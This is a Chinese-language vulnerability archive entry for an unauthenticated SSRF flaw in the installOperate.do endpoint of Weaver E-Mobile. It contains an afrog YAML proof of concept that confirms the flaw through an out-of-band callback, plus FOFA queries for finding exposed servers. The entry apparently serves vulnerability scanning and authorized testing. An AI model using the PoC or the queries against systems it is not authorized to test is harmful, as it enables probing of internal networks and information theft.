---
title: 'E-Mobile-installOperate.do-SSRF: 泛微E-Mobile installOperate.do SSRF漏洞'
cve: ''
severity: 高危
type: ''
vendor: 泛微
product: E-Mobile
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/weaver-E-Mobile-installoperate-ssrf.yaml
biupoc_url: https://poc.biu.life/ti/GVRWOc1rlHdckReD25KGt4PZUVhBt7XKitxzDYXPgYF-yn9XYqdEBBRGcM-UGeCkbScXbYjB6vhO3mqbu-SD-oqNNT-hCrW5YBf2blSWOA
references:
- https://github.com/Sec-Fork/POC-20240918/blob/main/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEE-Mobile%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3installOperate.do%E5%AD%98%E5%9C%A8SSRF%E6%BC%8F%E6%B4%9E.md
- https://comate.baidu.com/zh/page/hjvnc2brg2j
- https://cn-sec.com/archives/3006038.html
- https://ddpoc.com/DVB-2024-7612.html
- https://github.com/Co5mos/nuclei-tps/blob/main/http/vulnerabilities/weaver/emobile/emobile-installOperate-ssrf.yaml
- https://cn-sec.com/archives/2994982.html
- https://www.weaver.com.cn/cs/mobileDownload.html
- https://cn-sec.com/archives/3014611.html
- https://github.com/0day404/HV-2024-POC/blob/main/%E6%B3%9B%E5%BE%AEE-Mobile%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3installOperate.do%E5%AD%98%E5%9C%A8SSRF%E6%BC%8F%E6%B4%9E.md
- https://www.weaver.com.cn/cs/em6_full_log.html
- https://ddpoc.com/DVB-2024-7440.html
---

# E-Mobile-installOperate.do-SSRF: 泛微E-Mobile installOperate.do SSRF漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/GVRWOc1rlHdckReD25KGt4PZUVhBt7XKitxzDYXPgYF-yn9XYqdEBBRGcM-UGeCkbScXbYjB6vhO3mqbu-SD-oqNNT-hCrW5YBf2blSWOA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：E-Mobile
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

某微E-Mobile installOperate.do 接口处存在服务器请求伪造漏洞，未经身份验证的远程攻击者利用此漏洞扫描服务器所在的内网或本地端口，获取服务的banner信息，窥探网络结构，甚至对内网或本地运行的应用程序发起攻击，获取服务器内部敏感配置，造成信息泄露 fofa：title="Aviatrix Controller"FOFA：header="EMobileServer"

## PoC

```yaml
id: E-Mobile-installOperate.do-SSRF

info:
  name: 泛微E-Mobile installOperate.do SSRF漏洞
  author: avic123
  severity: HIGH
  verified: true
  description: |
    某微E-Mobile installOperate.do 接口处存在服务器请求伪造漏洞，未经身份验证的远程攻击者利用此漏洞扫描服务器所在的内网或本地端口，获取服务的banner信息，窥探网络结构，甚至对内网或本地运行的应用程序发起攻击，获取服务器内部敏感配置，造成信息泄露  fofa：title="Aviatrix Controller"
    FOFA：header="EMobileServer"
  reference:
    - https://cn-sec.com/archives/2999851.html
  tags: 泛微,Mobile,SSRF
  created: 2025/1/22

set:
  oob: oob()
  oobHTTP: oob.HTTP
rules:
  r0:
    request:
      method: GET
      path: /install/installOperate.do?svrurl={{oobHTTP}}
    expression: response.status == 302 && oobCheck(oob, oob.ProtocolHTTP, 3)
expression: r0()
```

独立文件：[`pocs/2025/2025_e-mobile-installoperate-do-ssrf-泛微e-mobile-installoperate-do-ssrf漏洞.yaml`](../../pocs/2025/2025_e-mobile-installoperate-do-ssrf-泛微e-mobile-installoperate-do-ssrf漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/weaver-E-Mobile-installoperate-ssrf.yaml
- https://github.com/Sec-Fork/POC-20240918/blob/main/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEE-Mobile%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3installOperate.do%E5%AD%98%E5%9C%A8SSRF%E6%BC%8F%E6%B4%9E.md
- https://comate.baidu.com/zh/page/hjvnc2brg2j
- https://cn-sec.com/archives/3006038.html
- https://ddpoc.com/DVB-2024-7612.html
- https://github.com/Co5mos/nuclei-tps/blob/main/http/vulnerabilities/weaver/emobile/emobile-installOperate-ssrf.yaml
- https://cn-sec.com/archives/2994982.html
- https://www.weaver.com.cn/cs/mobileDownload.html
- https://cn-sec.com/archives/3014611.html
- https://github.com/0day404/HV-2024-POC/blob/main/%E6%B3%9B%E5%BE%AEE-Mobile%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3installOperate.do%E5%AD%98%E5%9C%A8SSRF%E6%BC%8F%E6%B4%9E.md
- https://www.weaver.com.cn/cs/em6_full_log.html
- https://ddpoc.com/DVB-2024-7440.html
